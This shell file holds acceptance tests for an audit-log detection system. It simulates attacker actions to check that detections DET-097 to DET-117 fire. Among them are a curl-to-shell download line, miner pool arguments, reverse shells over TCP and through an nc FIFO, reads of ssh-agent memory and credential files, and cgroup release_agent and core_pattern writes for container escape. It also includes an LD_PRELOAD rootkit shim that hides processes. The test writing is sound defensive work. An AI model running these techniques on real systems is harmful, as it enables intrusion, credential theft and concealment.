# shellcheck shell=sh
# Tests 88-93: correlated events (enricher) and host state (process watcher), DET-097 to DET-117.
# Sourced by tests/acceptance/run.sh (uses its helpers and counters); not run on its own.
# Addresses and names are those reserved for documentation (RFC 5737, RFC 2606). Programs of the attack are copies of
# dash or small scripts with the attacker's names: nothing is downloaded, stopped or removed.

corr_start() { # corr_start <N>: sets elog, ei, es; fails (SKIP) without the enricher
  elog=/var/log/auditd-modular/audit.log
  [ -f "$elog" ] && systemctl is-active --quiet auditd-modular-enrich || { echo "SKIP  #$1 enricher not installed"; return 1; }
  es=$(wc -l < "$elog"); ei=$(stat -c %i "$elog"); rm -f "$CAP/EVENT-test$1.json"
}

# corr_check <N> <count>: reads python code from standard input; it uses evs (the new events), dets(e), report(name, ok, events)
corr_check() {
  n=$1; want=$2; code=$(cat)
  newlines "$elog" "$ei" "$es" > "$CAP/.new.$n"
  pyc python3 -I -c '
import json, sys
n, tag, cap, f = sys.argv[1:5]
evs = []
for ln in open(f, encoding="utf-8", errors="replace"):
    try: evs.append(json.loads(ln))
    except ValueError: pass
def dets(e): return e["EVENT"].get("DET", [])
def eid(e): return e["EVENT"]["EventID"]
def argv(e): return " ".join(a if isinstance(a, str) else "..." for a in (e.get("EXECVE") or {}).get("ARGV", []))  # Laurel puts an object where it cut a long line
def msg(e):
    m = (e.get("USER") or {}).get("msg") or ""
    return m.get("text", "") if isinstance(m, dict) else m
def report(name, got, ok=None):
    ok = bool(got) if ok is None else ok
    for e in (got if isinstance(got, list) else [])[:3]: open(cap, "a").write(json.dumps(e) + "\n")
    print("%s  #%s %s" % ("PASS" if ok else "FAIL", n, name))
'"$code" "$n" "$TAG" "$CAP/EVENT-test$n.json" "$CAP/.new.$n"
  rm -f "$CAP/.new.$n"; tally "$n" "$want"
}

# 88: program starts
t88() { corr_start 88 || return
  d=$(mktemp -d /tmp/acc88.XXXXXX); b="$d/bin"; mkdir "$b"
  # stand-ins for the labels, which go by the program's file name; dash runs `-c :` and exits. A plain copy of dash is known as
  # dash whatever its name is (rust/src/identity.rs, tests 103 and 104), so these get another build ID
  python3 -I -c '
import sys
d = open("/usr/bin/dash", "rb").read(); i = d.index(b"\x04\0\0\0\x14\0\0\0\x03\0\0\0GNU\0") + 16
for p in sys.argv[1:]: open(p, "wb").write(d[:i] + b"acceptance test 88.." + d[i + 20:])' "$b/curl" "$b/vim" "$b/gcore" "$b/systemctl" "$b/lvremove" "$b/btrfs"
  chmod 755 "$b"/*
  "$b/lvremove" -c : "$TAG-88a"; "$b/btrfs" -c : "$TAG-88b" 2>/dev/null
  # what the kernel records is the command line: the arguments of a miner, of a service manager
  sh -c ': "$@"' "$TAG-88c" -o stratum+tcp://pool.example.com:3333 --donate-level 1
  python3 -I -c 'import os, sys; os.execv(sys.argv[1], ["systemctl", "stop", "rsyslog.service", sys.argv[2]])' "$b/systemctl" "$TAG-88d" 2>/dev/null
  python3 -I -c 'import os, sys; os.execv(sys.argv[1], ["systemctl", "status", "rsyslog.service", sys.argv[2]])' "$b/systemctl" "$TAG-88e" 2>/dev/null
  python3 -I -c 'import os, sys; os.execv(sys.argv[1], ["gcore", "-o", "/dev/null", "4242"])' "$b/gcore" 2>/dev/null
  # download and run: a command line, a pipe, a file
  sh -c "true $TAG-88f || curl -s http://192.0.2.1/x | sh"
  sh -c "true $TAG-88g; curl -s http://192.0.2.1/x -o /tmp/x"  2>/dev/null
  ( cd "$d" && "$b/curl" -c ": $TAG-88h" | /bin/sh )
  "$b/curl" -c "printf '#!/bin/sh\n:\n' > $d/dl.sh"; chmod 755 "$d/dl.sh"; "$d/dl.sh" "$TAG-88i"
  # SSH: a destination that does not resolve, another user's agent socket
  ssh -o BatchMode=yes -o ConnectTimeout=1 "$TAG@host.invalid" true >/dev/null 2>&1
  nb=$(id -u nobody); mkdir "$d/agent"; python3 -I -c 'import os, socket, sys; s = socket.socket(socket.AF_UNIX); s.bind(sys.argv[1]); os.chown(sys.argv[1], int(sys.argv[2]), -1)' "$d/agent/s" "$nb"
  SSH_AUTH_SOCK="$d/agent/s" ssh-add -l >/dev/null 2>&1
  # discovery: eight commands in one session
  python3 -I -c '
import subprocess
for c in (["id"], ["whoami"], ["uname", "-a"], ["hostname"], ["ps"], ["df"], ["uptime"], ["who"], ["lsblk"], ["ss", "-l"]):
    subprocess.run(c, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)'
  # sudo: an editor that starts a shell; a shell started by sudo itself
  sudo -n "$b/vim" -c "/bin/sh -c ': $TAG-88j'; :" ; sudo -n /bin/sh -c ": $TAG-88k"
  # a database server that starts a shell: Laurel labels it by its path, so a copy at a path of its own that does not exist
  pg=/usr/lib/postgresql/99/bin; made=0
  if [ ! -e "$pg" ] && id nobody >/dev/null 2>&1 && grep -q db_server /etc/laurel/config.toml; then
    [ -e /usr/lib/postgresql ] || made=1
    mkdir -p "$pg"; cp /usr/bin/dash "$pg/postgres"
    systemd-run --quiet --wait --collect -p User=nobody "$pg/postgres" -c "/bin/sh -c ': $TAG-88l'; :" >/dev/null 2>&1
    rm -f "$pg/postgres"; rmdir "$pg" "${pg%/bin}"; [ $made -eq 0 ] || rmdir /usr/lib/postgresql
  fi
  sleep 3; rm -rf "$d"
  corr_check 88 16 <<'P'
def by(t, d): return [e for e in evs if eid(e) == 1 and tag + t in argv(e) and d in dets(e)]
def none(t, d): return [e for e in evs if eid(e) == 1 and tag + t in argv(e)] and not by(t, d)
report("DET-106 lvremove, btrfs is not enough without a subcommand", by("-88a", "DET-106"), bool(by("-88a", "DET-106")) and bool(none("-88b", "DET-106")))
g = by("-88c", "DET-098"); report("DET-098 miner arguments", g, bool(g) and g[0]["EVENT"]["Mining"]["Indicator"] == "Arguments" and "T1496.001" in g[0]["EVENT"]["MITRE"])
g = by("-88d", "DET-109"); report("DET-109 logging service stopped", g, bool(g) and g[0]["EVENT"]["Service"] == {"Action": "stop", "Units": ["rsyslog.service"]})
report("DET-109 not for status", [], bool(none("-88e", "DET-109")))
g = [e for e in evs if "DET-114" in dets(e) and eid(e) == 1]; report("DET-114 gcore", g, bool(g) and g[0]["EVENT"]["Memory"] == {"Tool": "gcore", "TargetProcessId": 4242})
g = by("-88f", "DET-107"); report("DET-107 download piped to a shell, command line", g, bool(g) and g[0]["EVENT"]["Download"]["Type"] == "CommandLine")
report("DET-107 not for a download alone", [], bool(none("-88g", "DET-107")))
g = [e for e in evs if (e["EVENT"].get("Download") or {}).get("Type") == "Pipe"]; report("DET-107 two programs of one pipe", g)
g = by("-88i", "DET-107"); report("DET-107 downloaded file run, with the event that wrote it", g, bool(g) and g[0]["EVENT"]["Download"]["Type"] == "File"
    and any(e["ID"] == g[0]["EVENT"]["Download"]["DownloadEvent"] and eid(e) in (11, 29) for e in evs))
g = by("@host.invalid", "DET-112"); report("DET-112 outbound SSH", g, bool(g) and g[0]["EVENT"]["Ssh"] == {"Destination": "host.invalid", "User": tag})
g = [e for e in evs if "DET-113" in dets(e) and "/tmp/acc88." in e["EVENT"]["SshAgent"]["Socket"]]; report("DET-113 agent of another user", g)
g = [e for e in evs if "DET-111" in dets(e)]; report("DET-111 discovery burst, once", g, len([e for e in g if e["EVENT"]["Burst"]["Count"] == 8]) >= 1)
g = by("-88j", "DET-115"); report("DET-115 shell from an editor under sudo", g, bool(g) and g[0]["EVENT"]["Sudo"] == {"Program": "vim"})
report("DET-115 not for sudo sh", [], bool(none("-88k", "DET-115")))
g = by("-88l", "DET-100"); report("DET-100 shell started by a database server", g, bool(g) and g[0]["EVENT"]["Service"] == {"Role": "db_server", "ParentProgram": "postgres", "Kind": "shell"})
report("DET-100 not for the server itself", [], bool([e for e in evs if (e.get("SYSCALL") or {}).get("exe", "").endswith("/99/bin/postgres")]) and not [e for e in evs if "DET-100" in dets(e) and e["SYSCALL"]["exe"].endswith("/postgres")])
P
}

# 89: failed logins. The records are written with libaudit as PAM writes them (audit_log_acct_message(3)): real
# guessing against sshd would need its cooperation (MaxAuthTries, fail2ban)
t89() { corr_start 89 || return
  python3 -I -c '
import ctypes, sys
try: a = ctypes.CDLL("libaudit.so.1", use_errno=True)
except OSError: sys.exit(3)
fd = a.audit_open()
f = a.audit_log_acct_message
f.argtypes = [ctypes.c_int, ctypes.c_int, ctypes.c_char_p, ctypes.c_char_p, ctypes.c_char_p, ctypes.c_uint, ctypes.c_char_p, ctypes.c_char_p, ctypes.c_char_p, ctypes.c_int]
def auth(user, addr, ok): f(fd, 1100, b"/usr/sbin/sshd", b"PAM:authentication", user.encode(), 0xffffffff, None, addr.encode(), b"ssh", ok)
t = sys.argv[1]
for i in range(12): auth(t + "-g", "192.0.2.11", 0)      # guessing
auth(t + "-g", "192.0.2.11", 1)                          # and it worked
for i in range(6): auth("%s-s%d" % (t, i), "192.0.2.12", 0)  # spraying
for i in range(3): auth(t + "-t", "192.0.2.13", 0)       # three typing errors
auth(t + "-t", "192.0.2.13", 1)' "$TAG"
  [ $? -ne 3 ] || { echo "SKIP  #89 no libaudit.so.1"; return; }
  sleep 2
  corr_check 89 5 <<'P'
def ip(a): return [e for e in evs if eid(e) == 132 and "USER_AUTH" in e and ((e["USER_AUTH"].get("msg") or {}).get("addr") == a)]
def burst(a, t): return [e for e in ip(a) if "DET-103" in dets(e) and e["EVENT"]["Burst"]["Type"] == t]
report("EventID 132 for USER_AUTH", ip("192.0.2.11"), len(ip("192.0.2.11")) == 13)
g = burst("192.0.2.11", "PasswordGuessing"); report("DET-103 guessing, once, at the tenth failure", g, len(g) == 1 and g[0]["EVENT"]["Burst"]["Count"] == 10)
g = burst("192.0.2.11", "SuccessAfterFailures"); report("DET-103 success after failures", g, len(g) == 1 and g[0]["EVENT"]["Burst"]["Count"] == 12)
g = burst("192.0.2.12", "PasswordSpraying"); report("DET-103 spraying", g, len(g) == 1 and g[0]["EVENT"]["Burst"]["Accounts"] == 5)
report("three failures and a success: nothing", [], len(ip("192.0.2.13")) == 4 and not [e for e in ip("192.0.2.13") if "DET-103" in dets(e)])
P
}

# 90: DNS. A small server on a loopback address of its own answers NXDOMAIN; no query leaves the host
t90() { corr_start 90 || return
  systemctl is-active --quiet auditd-modular-dnswatch || { echo "SKIP  #90 DNS watcher not installed"; return; }
  python3 -I -c '
import hashlib, os, socket, struct, sys, threading, time
srv = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
try: srv.bind(("127.0.0.90", 53))
except OSError: sys.exit(3)
def serve():
    while True:
        q, a = srv.recvfrom(4096)
        srv.sendto(q[:2] + b"\x81\x83" + q[4:6] + b"\0" * 6 + q[12:], a)
threading.Thread(target=serve, daemon=True).start()
def ask(name, t):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(1)
    s.sendto(struct.pack(">HHHHHH", os.getpid() & 0xffff, 256, 1, 0, 0, 0) + b"".join(bytes([len(l)]) + l.encode() for l in name.split(".")) + b"\0" + struct.pack(">HH", t, 1), ("127.0.0.90", 53))
    try: s.recv(4096)
    except OSError: pass
    s.close(); time.sleep(0.01)
n = os.getpid()
for i in range(20): ask(hashlib.sha256(b"%d%d" % (n, i)).hexdigest()[:40] + ".tun%d.example" % n, 1)
for i in range(35): ask("t%d.txt%d.example" % (i % 3, n), 10 if i % 2 else 16)
for i in range(25): ask("%s.example" % hashlib.md5(b"%d-%d" % (n, i)).hexdigest()[:9], 1)
ask("xmr.pool.minexmr.com", 1)
print(n)' > "$CAP/.t90"
  [ $? -ne 3 ] || { echo "SKIP  #90 port 53 of 127.0.0.90 is in use"; return; }
  rm -f "$CAP/.t90"; sleep 4
  corr_check 90 5 <<'P'
q = [e for e in evs if eid(e) == 22]
def b(t): return [e for e in q if "DET-104" in dets(e) and e["EVENT"]["Burst"]["Type"] == t]
g = b("DnsLongNames"); report("DET-104 long random names under one domain", g, len(g) == 1 and g[0]["EVENT"]["Burst"]["Domain"].startswith("tun"))
g = b("DnsTxtQueries"); report("DET-104 TXT and NULL queries", g, len(g) == 1 and g[0]["EVENT"]["Burst"]["Domain"].startswith("txt"))
g = b("DnsNxDomains"); report("DET-104 many domains that do not exist, one process", g, len(g) == 1)
report("type NULL has its name", [e for e in q if "type=\"NULL\"" in msg(e) or "type=NULL" in msg(e)])
g = [e for e in q if "DET-098" in dets(e)]; report("DET-098 name of a mining pool", g, bool(g) and g[0]["EVENT"]["Mining"] == {"Indicator": "PoolDomain", "Value": "xmr.pool.minexmr.com"})
P
}

# 91: files
t91() { corr_start 91 || return
  [ "$(cat /proc/self/loginuid)" != 4294967295 ] || { echo "SKIP  #91 needs a login session (module 35 records those)"; return; }
  d=$(mktemp -d /var/tmp/acc91.XXXXXX)
  python3 -I -c '
import os, sys, time
d = sys.argv[1]
def part(n):
    if os.fork() == 0:
        n(); os._exit(0)
    os.wait()
def ext():
    for i in range(40): open("%s/a%d.doc" % (d, i), "w").close()
    for i in range(40): os.rename("%s/a%d.doc" % (d, i), "%s/a%d.doc.locked" % (d, i))
def mass():
    for i in range(520): open("%s/m%d" % (d, i), "w").close()
    for i in range(520): os.unlink("%s/m%d" % (d, i))
def few():
    for i in range(20): open("%s/f%d" % (d, i), "w").close()
    for i in range(20): os.rename("%s/f%d" % (d, i), "%s/f%d.bak" % (d, i))
part(ext); part(mass); part(few)
t = sys.argv[2]
open("/tmp/.%s-h" % t, "w").close(); os.mkdir("/dev/shm/.%s-d" % t); os.mkdir("/tmp/%s-p" % t); os.mkdir("/tmp/%s-p/..." % t)
open("/tmp/.%s.swp" % t, "w").close(); open("/tmp/%s-n" % t, "w").close(); os.rename("/tmp/%s-n" % t, "/tmp/.%s-r" % t)
for f in ("/tmp/.%s-h", "/tmp/.%s.swp", "/tmp/.%s-r"): os.unlink(f % t)
for f in ("/dev/shm/.%s-d", "/tmp/%s-p/...", "/tmp/%s-p"): os.rmdir(f % t)' "$d" "$TAG"
  # vim itself: its swap file is no hidden file of an attacker
  if [ -x /usr/bin/vim ]; then echo x > "/tmp/$TAG-v"; vim -u NONE -es -c 'normal ix' -c 'preserve' -c 'q!' "/tmp/$TAG-v" </dev/null >/dev/null 2>&1; rm -f "/tmp/$TAG-v" "/tmp/.$TAG-v.swp"; fi
  rm -rf "$d"; sleep 4
  corr_check 91 7 <<'P'
def b(t): return [e for e in evs if "DET-105" in dets(e) and e["EVENT"]["Burst"]["Type"] == t]
g = b("MassRenameExtension"); report("DET-105 the same extension added", g, len(g) == 1 and g[0]["EVENT"]["Burst"]["Extension"] == ".locked")
g = b("MassDelete"); report("DET-105 mass delete, once", g, len(g) == 1 and g[0]["EVENT"]["Burst"]["Count"] == 500)
def made(p): return [e for e in evs if eid(e) in (11, 29, 100) and any(i.get("name") == p and i.get("nametype") == "CREATE" for i in e.get("PATH", []))]
def hid(p): return [e for e in made(p) if "DET-117" in dets(e)]
report("DET-117 hidden file", hid("/tmp/.%s-h" % tag))
report("DET-117 hidden directories", hid("/dev/shm/.%s-d" % tag), bool(hid("/dev/shm/.%s-d" % tag)) and bool(hid("/tmp/%s-p/..." % tag)))
report("DET-117 renamed to a hidden name", hid("/tmp/.%s-r" % tag))
report("DET-117 the name of a swap file, by a program that is not vim; not a normal name", hid("/tmp/.%s.swp" % tag), bool(hid("/tmp/.%s.swp" % tag)) and not hid("/tmp/%s-n" % tag))
report("DET-117 not for a swap file of vim", [], not [e for e in evs if "DET-117" in dets(e) and "-v.swp" in json.dumps(e)])
P
}

# 92: what the process watcher finds
t92() { corr_start 92 || return
  systemctl is-active --quiet auditd-modular-procwatch || { echo "SKIP  #92 process watcher not installed"; return; }
  d=$(mktemp -d /tmp/acc92.XXXXXX); old=$(cat /proc/sys/kernel/core_pattern)
  trap 'printf "%s\n" "$old" > /proc/sys/kernel/core_pattern' EXIT INT TERM
  python3 -I -c '
import os, socket, subprocess, sys, time
d = sys.argv[1]
l = socket.socket(); l.bind(("127.0.0.92", 0)); l.listen(8); port = l.getsockname()[1]
c = socket.create_connection(("127.0.0.92", port)); s, _ = l.accept()
p = [subprocess.Popen(["/bin/sh", "-c", "sleep 5; : acc92-rev"], stdin=c, stdout=c, stderr=c)]  # sh -i >& /dev/tcp/...
c2 = socket.create_connection(("127.0.0.92", port)); s2, _ = l.accept()
a, b = socket.socketpair()
p.append(subprocess.Popen(["/bin/sh", "-c", "sleep 5; : acc92-unix"], stdin=a, stdout=a))            # a Unix socket is no network
os.mkfifo(d + "/f")
p.append(subprocess.Popen("/bin/sh -c \"sleep 5; cat; : acc92-pipe\" < %s/f | nc 127.0.0.92 %d > %s/f" % (d, port, d), shell=True, start_new_session=True))
s3, _ = l.accept()
# the memory of a process that holds keys: an agent of our own, opened and not read
ag = subprocess.Popen(["ssh-agent", "-D", "-a", d + "/agent"], stdout=subprocess.DEVNULL); time.sleep(4.5)
m = open("/proc/%d/mem" % ag.pid, "rb"); time.sleep(0.5); m.close()
ag.terminate(); s3.close(); os.killpg(p[2].pid, 9); [x.kill() for x in p]' "$d" 2>/dev/null
  echo "core.acc92.%p" > /proc/sys/kernel/core_pattern; sleep 5; printf '%s\n' "$old" > /proc/sys/kernel/core_pattern
  trap - EXIT INT TERM
  # cgroup v1: a named hierarchy without a controller, as an escape from a container makes one
  cg=0; mkdir "$d/cg"
  if mount -t cgroup -o none,name=acc92 cgroup "$d/cg" 2>/dev/null; then
    cg=1; sleep 12; echo "$d/x" > "$d/cg/release_agent"; sleep 12; umount "$d/cg"
  fi
  # a hidden process: a listing of /proc without it, as a rootkit gives, for one run of the check
  hid=-1
  if command -v cc >/dev/null; then
    cat > "$d/h.c" <<'C'
#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <string.h>
struct dirent64 *readdir64(DIR *d) {
    static struct dirent64 *(*r)(DIR *);
    if (!r) r = dlsym(RTLD_NEXT, "readdir64");
    struct dirent64 *e;
    while ((e = r(d)) && !strcmp(e->d_name, getenv("ACC92_HIDE")));
    return e;
}
C
    sleep 30 & sp=$!
    cc -shared -fPIC -o "$d/h.so" "$d/h.c" && ACC92_HIDE=$sp LD_PRELOAD="$d/h.so" /usr/local/sbin/auditd-modular-procwatch --hidden-scan > "$d/out"
    hid=0; grep -q "^HIDDEN_PROCESS pid=$sp .*comm=\"sleep\"" "$d/out" && grep -q '^hidden processes: 1$' "$d/out" && hid=1
    /usr/local/sbin/auditd-modular-procwatch --hidden-scan | grep -q '^hidden processes: 0$' || hid=0
    kill $sp
  fi
  sleep 2; rm -rf "$d"
  if [ $hid -ge 0 ]; then [ $hid -eq 1 ] && { echo "PASS  #92 DET-108 hidden process found, none without the rootkit"; PASS=$((PASS + 1)); } || { echo "FAIL  #92 DET-108 hidden process"; FAIL=$((FAIL + 1)); }
  else echo "SKIP  #92 DET-108: no C compiler"; fi
  if [ $cg -eq 1 ]; then corr_check 92 7 <<P
$T92
g = [e for e in h if "KERNEL_HELPER name=release_agent:" in msg(e) and "acc92" in msg(e)]; report("DET-101 release_agent of cgroup v1", g)
P
  else echo "SKIP  #92 release_agent: no cgroup v1 on this kernel"; corr_check 92 6 <<P
$T92
P
  fi
}
T92='h = [e for e in evs if msg(e).startswith("auditd-modular-hostwatch ")]
def hx(s): return s.encode().hex().upper()
r = [e for e in h if " SOCKET_SHELL " in msg(e)]
g = [e for e in r if hx("acc92-rev") in msg(e)]; report("DET-097 shell on a TCP connection, once", g, len(g) == 1 and eid(g[0]) == 150 and "via=socket" in msg(g[0]) and "127.0.0.92:" in msg(g[0]) and "T1059.004" in g[0]["EVENT"]["MITRE"])
g = [e for e in r if hx("acc92-pipe") in msg(e)]; report("DET-097 shell fed by nc through a FIFO", g, bool(g) and "via=pipe" in msg(g[0]))
report("DET-097 not for a Unix socket", [], not [e for e in r if hx("acc92-unix") in msg(e)])
g = [e for e in h if " MEMORY_OPEN " in msg(e) and "target=ssh-agent" in msg(e)]; report("DET-114 memory of ssh-agent opened, with the reader", g, bool(g) and eid(g[0]) == 10 and "comm=\"python3" in msg(g[0]))
g = [e for e in evs if (e["EVENT"].get("KernelHelper") or {}).get("Name") == "core_pattern"]; report("DET-101 core_pattern opened for writing (audit)", g, bool(g) and eid(g[0]) == 152 and "T1611" in g[0]["EVENT"]["MITRE"])
g = [e for e in h if "KERNEL_HELPER name=core_pattern" in msg(e)]; report("DET-101 core_pattern changed and restored (values)", g, len(g) == 2 and "new=\"core.acc92.%p\"" in msg(g[0]).replace("%25", "%"))'

# 93: the new rules
t93() { corr_start 93 || return
  d=$(mktemp -d /tmp/acc93.XXXXXX); made=0
  auditctl -l | grep -q 'path=/root/.pgpass .*tactic_cred_files' || { echo "FAIL  #93 no rule for /root/.pgpass (deploy.sh --host-rules)"; FAIL=$((FAIL + 1)); rm -rf "$d"; return; }
  [ -e /root/.pgpass ] || { made=1; (umask 077; : > /root/.pgpass); }
  cat /root/.pgpass >/dev/null; ls -l /root/.pgpass >/dev/null; [ $made -eq 0 ] || rm -f /root/.pgpass
  k=$(ls /etc/ssh/ssh_host_*_key 2>/dev/null | head -1)
  [ -z "$k" ] || { cat "$k" >/dev/null; ssh-keygen -y -f "$k" >/dev/null; }
  sock=0
  if [ ! -e /run/docker.sock ]; then sock=1
    python3 -I -c '
import os, socket
l = socket.socket(socket.AF_UNIX); l.bind("/run/docker.sock"); l.listen(1)
c = socket.socket(socket.AF_UNIX); c.connect("/run/docker.sock"); c.close(); l.close(); os.unlink("/run/docker.sock")'
  fi
  # the clock set to the time it shows; its state read (not an event); promiscuous mode on the loopback interface
  python3 -I -c '
import ctypes, socket, struct, time
time.clock_settime(time.CLOCK_REALTIME, time.clock_gettime(time.CLOCK_REALTIME))
ctypes.CDLL(None).adjtimex(ctypes.create_string_buffer(256))
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, 0)
s.setsockopt(263, 1, struct.pack("iHH8s", socket.if_nametoindex("lo"), 1, 0, b""))
s.close()'
  sleep 3; rm -rf "$d"
  if [ $sock -eq 1 ]; then P93='g = [e for e in evs if eid(e) == 109]; report("DET-102 connect to docker.sock", g, bool(g) and "DET-102" in dets(g[0]) and "T1611" in g[0]["EVENT"]["MITRE"])'
  else P93='report("DET-102 a container runtime is here: rule loaded", [], True)'; auditctl -l | grep -q runtime_socket || P93='report("DET-102 rule loaded", [], False)'; fi
  corr_check 93 6 <<P
def cred(p, c): return [e for e in evs if eid(e) == 106 and "DET-099" in dets(e) and e["SYSCALL"]["comm"] == c and any(i.get("name") == p for i in e.get("PATH", []))]
g = cred("/root/.pgpass", "cat"); report("DET-099 credential file read, not ls", g, len(g) == 1 and not [e for e in evs if e.get("SYSCALL", {}).get("comm") == "ls" and "DET-099" in dets(e)])
report("DET-099 host key read by cat, not by ssh-keygen", cred("$k", "cat"), bool(cred("$k", "cat")) and not cred("$k", "ssh-keygen"))
$P93
g = [e for e in evs if eid(e) == 129 and e["SYSCALL"]["comm"].startswith("python3")]; report("DET-116 clock set, its state read is dropped", g, len(g) == 1 and g[0]["EVENT"]["Clock"]["Action"] == "set")
g = [e for e in evs if eid(e) == 136 and "DET-110" in dets(e)]; report("DET-110 promiscuous mode", g, bool(g))
report("DET-116 no adjustment by the time service", [], not [e for e in evs if eid(e) == 129 and e["SYSCALL"]["exe"].endswith("/chronyd")])
P
}
